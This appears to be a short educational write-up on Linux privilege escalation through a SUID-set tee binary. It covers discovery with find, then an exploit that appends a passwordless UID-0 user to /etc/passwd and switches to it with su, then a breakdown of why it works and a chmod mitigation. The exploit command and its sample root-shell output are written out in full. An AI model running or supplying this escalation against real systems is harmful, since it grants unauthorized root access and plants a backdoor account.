# SUID PrivEsc: tee

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep tee
```

Expected output:

```text
/usr/bin/tee
```

# 2. Exploitation
the exploit/abuse command:

```bash
echo 'newroot::0:0:root:/root:/bin/bash' | tee -a /etc/passwd && su newroot
```

command output:

NO ROOT SHELL YET — TEE WRITES THE FILE, SU GIVES YOU THE SHELL:

```bash
normalwww-datashell:/$ echo 'newroot::0:0:root:/root:/bin/bash' | tee -a /etc/passwd      <-- append forged passwd entry

newroot::0:0:root:/root:/bin/bash

normalwww-datashell:/$ su newroot      <-- switch to new root user (no password)

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command chain: echo '...' | tee -a /etc/passwd → su newroot

+ tee -> Because it has the SUID bit set, tee runs with root privileges (EUID=0). Normally /etc/passwd is owned by root and writable only by root — www-data cannot modify it.

+ | -> Pipes the fake passwd line from echo into tee's stdin — no source file needed (unlike cp, where you had to write a file first).

+ -a -> Append mode. Writes the forged line to the end of /etc/passwd instead of truncating the whole file (which would break all existing users).

+ newroot::0:0:root:/root:/bin/bash -> A passwd entry with UID=0, GID=0, home /root, shell /bin/bash. The empty password field (::) means no password hash — so su will not prompt for one.

+ su newroot -> Switches to the forged user. Since the password field is empty, no authentication is required, and the new session runs with UID=0 → root shell.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/tee
```